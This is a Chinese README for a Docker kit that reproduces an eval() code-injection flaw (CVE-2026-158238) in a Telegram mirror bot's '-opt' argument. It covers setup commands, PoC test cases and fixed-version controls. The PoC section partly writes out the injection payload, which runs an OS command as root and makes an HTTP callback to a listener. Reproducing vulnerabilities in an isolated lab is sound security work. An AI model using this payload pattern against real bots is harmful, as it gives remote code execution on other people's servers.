# mirror-leech-telegram-bot 736796e0 —— CVE-2026-158238 复现交付

本目录是一个可一键复现 **CVE-2026-158238**（CVSS 8.8 HIGH，CWE-95）的 Docker 环境与证据交付：

- `CVE-2026-158238`：`anasty17/mirror-leech-telegram-bot` 在提交 `bdbf0d0` 之前的
  `bot/modules/ytdlp.py` 中，`YtDlp.new_event()` 第 326 行把 `/ytdl` / `/ytdlleech` 的
  `-opt` 参数交给 Python `eval()`。已授权群（`AUTHORIZED_CHATS`）的**普通成员（非 owner）**
  发送带恶意 `-opt` 的 `/ytdl` / `/ytdlleech` 命令，即可以 bot 进程权限执行 Python 代码与
  OS 命令（本交付镜像中 bot 进程为 root）。修复提交 `bdbf0d0` 把 `eval()` 换成
  `safe_eval()`（`ast.parse` + `literal_eval`）。
- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-158238.md`
- PoC：`poc/cve-2026-158238.py`
- 证据：`evidence/CVE-2026-158238.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选文档：`docs/CVE-2026-158238-nvd-candidates.md`（本轮检索命中 1 条即种子自身，
  `selected=0`，无可复现候选）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158238 | PASS | 108 | evidence/CVE-2026-158238.pcap | poc/cve-2026-158238.py | REPORT-CVE-2026-158238.md | authorized-chat non-owner (/ytdl, uid 2000002 in chat -1001234567890) with -opt payload reached real YtDlp.new_event() eval(): OS command `id` wrote marker (content uid=0(root)) and eval'd payload performed HTTP callback GET /cve158238-trigger?nonce=RV-4dc5b181b7918096724709c7 to host (pcap frame 26); /ytdlleech variant likewise (frame 86); controls: unauthorized-chat member rejected by real CustomFilters.authorized (no exec, no callback), fixed commit bdbf0d0 safe_eval rejected the payload (malformed node or string, no exec). |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像内容

- `/app`：上游真实源码，**受影响提交** `736796e058717c19e8a44143b904066f950b6561`
- `/app-fixed`：上游真实源码，**修复提交** `bdbf0d01a45bdb21f8693c33bb150f9a707106c2`
  （仅作修复对照，非交付目标；PoC 用它验证 payload 不再被 `eval` 执行）
- Python 3.13 + 上游 `requirements.txt` 全量依赖（pyrogram/kurigram 2.2.28、yt-dlp 等）
- `/opt/repro/server.py` + `/opt/repro/run_case.py`：**离线本地更新源 harness**
  - 容器内 8080 端口 HTTP 服务：`GET /healthz`、`GET /info`、`POST /trigger`
  - 每个 `POST /trigger` 在独立子进程里导入指定源码树的**真实 `bot` 包**，复刻
    `python3 -m bot` 的关键路径：`Config.load()` → 按 `bot/core/startup.py` 逻辑加载
    `AUTHORIZED_CHATS` → 用真实 `pyrogram.Client` 调真实 `bot.core.handlers.add_handlers()`
    → 从已注册的 handler 里找到真实 `ytdl` / `ytdl_leech` `MessageHandler` → 用真实
    `pyrogram.types.Message/User/Chat` 构造消息 → 求值真实
    `command(...) & CustomFilters.authorized` → 调用真实 `ytdl()` 回调 →
    `bot_loop.create_task(YtDlp(...).new_event())` → 真实 `eval(args["-opt"])`
  - **不需要真实 Telegram 网络/凭据**：`BOT_TOKEN` 等是占位假值，容器不会连接 Telegram

### 构建材料（归档在兄弟目录）

按交付契约，构建脚本不进交付目录，已随 `clean-delivery.sh` 归档到
`../mirror-leech-telegram-bot_736796e_build/docker/`：

- `docker/Dockerfile` —— 基于 `python:3.13-slim`，装 libmagic1 + 上游 `requirements.txt`，
  拷入两棵源码树与 harness（**一键重建**：`docker build -t <前缀>/mirror-leech-bot:736796e .`）
- `docker/src_vuln/` —— 上游 commit `736796e058717c19e8a44143b904066f950b6561` 源码
- `docker/src_fixed/` —— 上游 commit `bdbf0d01a45bdb21f8693c33bb150f9a707106c2` 源码（对照）
- `docker/repro/server.py`、`docker/repro/run_case.py` —— 离线 harness

## 导入镜像

```bash
# 校验交付 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准，没有 .tar.sha256 伴生文件）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 导入
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | /usr/bin/grep ':736796e$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

镜像名带本机私有前缀（见 `docker images` 输出）；`MANIFEST.json` 的 `image.tag` 只记录
`mirror-leech-bot:736796e`，导入后按上面的命令取实际镜像名。

## 启动与访问

```bash
docker rm -f mltb158238-repro >/dev/null 2>&1 || true
docker run -d --name mltb158238-repro -p 127.0.0.1:18080:8080 "$IMG"
# 等 harness 就绪（约 1 秒）
curl --noproxy '*' -sS http://127.0.0.1:18080/healthz
# {"status": "ok", "trees": {"vuln": "/app", "fixed": "/app-fixed"}}
curl --noproxy '*' -sS http://127.0.0.1:18080/info
# {"gateway": "172.17.0.1", "trees": ..., "vuln_commit": "736796e0...", "fixed_commit": "bdbf0d0..."}
```

- 只绑回环 `127.0.0.1:18080`（容器内 8080）；如用 `docker run -P` 会随机分配宿主端口，需
  `docker port mltb158238-repro` 现查。
- PoC 还需宿主侧的回调监听端口 `0.0.0.0:18081`（PoC 自己起监听；容器通过默认网桥网关
  `172.17.0.1` 回连）。

## 一键验证

```bash
# 1) 起环境（见上）
# 2) 直接跑 PoC（末行应为 REPRO_VERDICT: PASS ...）
REPRO_NONCE=RV-manual-1234 python3 poc/cve-2026-158238.py --target http://127.0.0.1:18080

# 3) 一体化验证（抓包 + nonce 绑定 + 回写 MANIFEST；KIT 指本 vul 插件 kit 目录）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-158238.py \
  --target http://127.0.0.1:18080 --cve CVE-2026-158238 --project "$PWD" \
  --capture-filter "tcp port 18080 or tcp port 18081" --iface any \
  --max-secs 120 --timeout 180 --update-manifest
# 末行应为 REPRO_VERIFY: PASS

# 4) 收尾
docker rm -f mltb158238-repro
```

PoC 做 4 个用例（每次在容器内新起子进程，约 3-4 秒/次）：

1. **触发 A**：已授权群（`-1001234567890`）非 owner 成员（`uid=2000002`，owner=`1000001`）发
   `/ytdl https://example.invalid/video -opt (__import__('os').system('id>/tmp/…'),__import__('urllib.request')…)`
   → 真实过滤器通过 → `new_event()` → `eval()`：OS 命令写出 `uid=0(root) …` 且 payload 回连宿主
   监听器（URL 带 `REPRO_NONCE`）。
2. **对照 B（授权）**：同用户、未授权群 → 真实 `CustomFilters.authorized` 为 False，不执行、
   无落盘、无回连。
3. **对照 C（修复）**：同样的已授权触发但 `mode=fixed`（`/app-fixed`，提交 `bdbf0d0`）→ 过滤器
   同样通过并进入 `new_event()`，但 `safe_eval` 抛 `malformed node or string`（bot 日志可见），
   payload 不执行、无落盘、无回连。
4. **变体 D**：`/ytdlleech` 同样走 `eval()` 并执行 payload、回连。

## 已知现象

- harness 触发日志里有 `bot - INFO - Config module not found, loading from environment variables...`
  和 `apscheduler ... Scheduler started`：这是真实 `bot/__init__.py` 的导入副作用，正常。
- `new_event()` 在 eval 之后因测试链接不是合法 URL 走 usage 分支，`send_message()` 会记录
  `bot - ERROR - Client has not been started yet`（离线 Client 未启动，不连 Telegram）。这是
  eval **之后**的日志，不影响结论。
- 容器内进程以 root 运行（`id` 输出 `uid=0(root)`），因此 payload 的 OS 命令权限 = root。
- PoC 默认回调端口 `18081` 被占用时，可用 `--callback-port` 换端口（抓包过滤器相应调整）。

## 这个环境不展示什么（边界）

- **没有真实 Telegram 网络**：update 由本地 HTTP harness 注入，使用真实 pyrogram 类型与真实
  注册的 handler/过滤器/回调，但未运行 pyrogram dispatcher 的完整分发链路。
- **未验证 eval 之后的下载/上传链路**：PoC 用无效链接，eval 之后 `is_url()` 为假直接返回。
- **未覆盖** `user_data`（数据库）授权路径（本环境按 `startup.py` 从 `AUTHORIZED_CHATS` 填充
  `auth_chats`）。
- 扩展复现：种子检索 `NVD_SEARCH: OK found=1 selected=0 channel=api+cveorg`（NVD 网页结果不可用，
  降级 NVD API keywordSearch；CVE.org 补全 CPE），没有可复现的候选；详见
  `docs/CVE-2026-158238-nvd-candidates.md`。

## 安全声明

- 本镜像内含**可被远程代码执行的漏洞版本**（`/app`），且 bot 进程为 root：
  **严禁**把映射端口暴露到公网或不可信网络，也不要挂载宿主敏感目录。仅用于本机/隔离实验。
- 已运行的实验容器请 `docker rm -f mltb158238-repro`；镜像只绑回环端口。
- 镜像里的 `BOT_TOKEN`/`TELEGRAM_API`/`TELEGRAM_HASH` 是占位假值，不是任何真实凭据。
